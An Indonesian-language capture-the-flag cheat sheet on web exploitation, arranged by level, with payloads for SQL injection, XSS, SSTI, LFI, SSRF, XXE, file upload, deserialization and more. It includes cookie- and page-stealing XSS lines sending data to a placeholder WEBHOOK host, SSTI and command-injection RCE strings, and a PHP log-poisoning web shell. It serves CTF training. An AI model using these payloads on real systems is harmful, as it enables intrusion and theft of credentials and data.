# Web Exploitation

Mencari dan memanfaatkan celah aplikasi web (SQLi, XSS, IDOR, SSTI, LFI, auth bypass) untuk mengambil flag.

## Alur soal

```
Baca soal ──► Recon ──► Petakan input ──► Uji celah (dasar → lanjut) ──► Rantai celah ──► Flag
```

Flag web biasanya ada di: database, file `/flag*` atau `/app/flag.txt`, environment variable, cookie/halaman admin, atau endpoint internal.

## Sinyal dari soal → dugaan celah

| Yang terlihat di soal | Dugaan pertama |
|-----------------------|----------------|
| Ada fitur "report URL ke admin" / bot | XSS, CSRF, XS-Leak |
| Fitur fetch URL, preview link, webhook, import dari URL | SSRF |
| Nama/input kita ditampilkan ulang lewat template | SSTI, XSS |
| Parameter `?page=`, `?file=`, `?lang=`, `?template=` | LFI / path traversal |
| Form login | SQLi, NoSQLi, auth bypass, default credential |
| Fitur upload | upload web shell, XXE (SVG/DOCX), path traversal nama file |
| Cookie berbentuk `eyJ...` | JWT / Flask session |
| ID angka/UUID di URL atau API | IDOR |
| Input diteruskan ke perintah sistem (ping, nslookup, convert) | command injection |
| Backend Node.js dengan merge/clone object | prototype pollution |
| Data ter-serialize (base64 pickle, `O:4:"User"`, `rO0AB`) | insecure deserialization |
| Source code diberikan | baca route & middleware; cari selisih dengan perilaku normal |

## Recon

```bash
ffuf -u http://target/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc all -fc 404
curl -sI http://target                       # header server & framework
git-dumper http://target/.git/ out/          # jika /.git terekspos
```

Cek manual: `robots.txt`, `sitemap.xml`, `/.git/`, `/.env`, `/backup.zip`, `*.bak`, komentar HTML, file JS (endpoint API tersembunyi), source map (`.js.map`).
Jika ada Dockerfile: lihat lokasi flag, versi dependency, user yang menjalankan app, dan service internal.

---

## Level 1: Dasar

### Information disclosure
- **Ciri:** soal poin kecil, tidak ada fitur menarik.
- **Cara menemukan:** view-source, DevTools (Network/Storage), file recon di atas, header response.
- **Eksploit:** ambil flag langsung, atau rekonstruksi source dari `.git` lalu baca riwayat commit (`git log -p`).

### SQL Injection (union / login bypass)
- **Ciri:** error database muncul, perilaku berbeda antara `'` dan `''`.
- **Cara menemukan:** sisipkan `'`, `"`, `' OR '1'='1` di setiap parameter.
- **Eksploit:**
  ```sql
  ' OR 1=1-- -
  ' UNION SELECT NULL,NULL,NULL-- -                           -- cari jumlah kolom
  ' UNION SELECT table_name,NULL FROM information_schema.tables-- -
  ' UNION SELECT group_concat(sql),NULL FROM sqlite_master-- -  -- SQLite
  ```
  Otomasi: `sqlmap -u "http://target/item?id=1" --batch --dump`.

### Reflected / stored XSS ke bot admin
- **Ciri:** ada bot yang mengunjungi URL; flag di cookie admin.
- **Cara menemukan:** input `<b>x</b>`; jika ter-render tebal, HTML tidak di-escape.
- **Eksploit:**
  ```html
  <script>fetch('https://WEBHOOK/?c='+document.cookie)</script>
  <img src=x onerror="fetch('https://WEBHOOK/?c='+btoa(document.cookie))">
  ```
  Webhook: webhook.site atau `python3 -m http.server` + tunnel.

### IDOR
- **Ciri:** resource diakses lewat ID (`/api/note/12`).
- **Cara menemukan:** ganti ID ke milik user lain/admin (`0`, `1`), coba method lain (`PUT`, `DELETE`), endpoint versi lama (`/api/v1/`).
- **Eksploit:** baca data admin yang berisi flag.

### LFI / path traversal dasar
- **Ciri:** parameter berisi nama file.
- **Cara menemukan:** `?page=../../../../etc/passwd`.
- **Eksploit:** baca `/flag`, `/proc/self/environ`, `/proc/self/cwd/app.py`.

### Command injection dasar
- **Ciri:** fitur ping/lookup/convert.
- **Cara menemukan:** `127.0.0.1;id`, `$(id)`, `` `id` ``, `|id`, `%0aid`.
- **Eksploit:** `;cat /flag*`.

### Cookie / parameter tampering
- **Ciri:** cookie `role=user`, `isAdmin=false`, base64 berisi JSON.
- **Eksploit:** ubah nilai, encode ulang, kirim.

---

## Level 2: Menengah

### Blind SQLi & bypass filter
- **Ciri:** tidak ada output/error, tapi respons berbeda saat kondisi benar/salah atau waktunya berbeda.
- **Eksploit:**
  ```sql
  ' AND (SELECT SUBSTR(flag,1,1) FROM flags)='f'-- -     -- boolean
  ' AND IF(1=1,SLEEP(3),0)-- -                           -- time (MySQL)
  ```
  Tulis skrip binary search per karakter. Bypass: `/**/` ganti spasi, `UnIoN`, `||` concat, string sebagai hex `0x666c6167`, `--tamper=space2comment`.

### SSTI → RCE
- **Ciri:** `{{7*7}}` → `49`. `{{7*'7'}}` → `7777777` berarti Jinja2; `49` berarti Twig.
- **Eksploit:**
  ```python
  {{ config }}
  {{ cycler.__init__.__globals__.os.popen('cat /flag*').read() }}
  {{ lipsum.__globals__['os'].popen('id').read() }}
  ```
  Engine lain: Twig `{{['id']|filter('system')}}`, ERB `<%= `id` %>`, Freemarker `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}`. Tool: SSTImap.

### LFI → baca source
- `php://filter/convert.base64-encode/resource=index.php`
- Bypass `replace("../","")`: `....//....//`.
- Python `os.path.join("/static", "/flag")` hasilnya `/flag`.

### Auth bypass (token & session)
- **JWT:** `alg: none`; crack secret lemah `hashcat -m 16500 jwt.txt rockyou.txt`; `kid` injection. Tool: jwt_tool.
- **Flask session:** `flask-unsign --unsign --cookie '...' --wordlist rockyou.txt`, lalu `--sign --secret '...'`.
- **NoSQL:** `{"username":"admin","password":{"$ne":null}}`, `$regex` untuk ekstrak per karakter.
- **PHP type juggling:** `"0e123"=="0e456"` true; `strcmp([], "x")` → NULL == 0; `md5([])` → NULL.

### SSRF ke layanan internal
- **Cara menemukan:** arahkan URL ke webhook dulu untuk memastikan server memang fetch.
- **Eksploit:** `http://127.0.0.1:<port>/admin`, `file:///flag`, cloud metadata `http://169.254.169.254/`.
- Bypass blacklist: `http://0/`, `http://[::]/`, `http://2130706433/`, DNS yang resolve ke 127.0.0.1, redirect dari server sendiri.

### XXE
- **Ciri:** input XML, upload SVG/DOCX/XLSX.
- ```xml
  <?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///flag">]><r>&x;</r>
  ```
  Tanpa output: blind XXE out-of-band dengan DTD eksternal.

### File upload bypass
- Ekstensi alternatif `.php5`, `.phtml`, `.phar`; double extension `shell.php.jpg`; magic bytes `GIF89a` di awal; upload `.htaccess` (`AddType application/x-httpd-php .jpg`); ubah `Content-Type`.

### Mass assignment
- Tambahkan field yang tidak ada di form: `{"username":"a","isAdmin":true}`.

---

## Level 3: Lanjut

### SSTI dengan filter ketat
```python
{{ lipsum|attr('\x5f\x5fglobals\x5f\x5f') }}                # tanpa "_"
{{ lipsum|attr(request.args.a) }}&a=__globals__              # string dari parameter lain
{{ ()|attr(request.cookies.a)|attr(request.cookies.b) }}    # tanpa titik & kurung siku
```
Bangun string dari `|join`, `|format`, `dict(a=1)|list|first`.

### XSS dengan CSP / sanitizer
- Cari sumber yang diizinkan CSP: JSONP endpoint, CDN dengan library lama (AngularJS gadget), `base-uri` tidak di-set (`<base href>`), `script-src 'nonce'` + nonce bocor.
- Cookie `HttpOnly`: curi isi halaman admin, bukan cookie: `fetch('/admin').then(r=>r.text()).then(t=>fetch('https://WEBHOOK/?d='+btoa(t)))`.
- DOM XSS: telusuri sink `innerHTML`, `eval`, `document.write`, `location`; DOM clobbering (`<a id=config href=...>`).
- Sanitizer (DOMPurify versi lama), mutation XSS, perbedaan parsing.

### Prototype pollution → RCE / bypass
- `{"__proto__":{"isAdmin":true}}` atau `constructor.prototype`.
- Gadget RCE: opsi `child_process` (`shell`, `NODE_OPTIONS`), template engine (EJS `outputFunctionName`, Pug).

### Deserialization
- Python pickle: `__reduce__` → `os.system`.
- PHP: `unserialize` + gadget chain (PHPGGC), `phar://` deserialization.
- Java: ysoserial. Node: `node-serialize` IIFE.

### LFI → RCE
- PHP filter chain generator (RCE dari `include` tanpa upload).
- Log poisoning (`User-Agent: <?php system($_GET[c]); ?>` lalu include access log).
- `pearcmd.php` (jika `register_argc_argv` aktif), session file, `/proc/self/fd/*`.

### SSRF lanjut
- `gopher://127.0.0.1:6379/_...` untuk perintah Redis (tulis web shell / cron).
- `gopher://` ke MySQL tanpa password, FastCGI (port 9000).
- DNS rebinding untuk lolos validasi resolve-then-fetch.

### Race condition
- **Ciri:** saldo, kupon, limit sekali pakai, cek lalu pakai (TOCTOU).
- Kirim request paralel: Burp Turbo Intruder / single-packet attack, atau `asyncio` + `httpx`.

### HTTP request smuggling & cache poisoning
- Front-end proxy + back-end berbeda: uji `CL.TE`, `TE.CL`, `TE.TE` obfuscation.
- Cache poisoning lewat header tak ter-key (`X-Forwarded-Host`).

### XS-Leak
- Bot admin punya halaman search berisi flag dan tidak ada XSS: bocorkan per karakter lewat perbedaan timing, frame count, error event, atau cache probing.

---

## Jalan buntu? Cek yang sering terlewat

- Sudah baca **semua** file source yang diberikan, termasuk config proxy (nginx) dan Dockerfile?
- Versi dependency punya CVE publik?
- Perbedaan parsing antara proxy dan app (path normalization `..;/`, `%2e`, trailing slash)?
- Encoding ganda (`%252e`), case (`/ADMIN`), method override (`X-HTTP-Method-Override`)?
- Endpoint debug (`/console` Werkzeug, `/actuator`, GraphQL introspection)?

## Tool

Burp Suite, ffuf, sqlmap, SSTImap, flask-unsign, jwt_tool, git-dumper, PHPGGC, ysoserial, CyberChef, webhook.site.
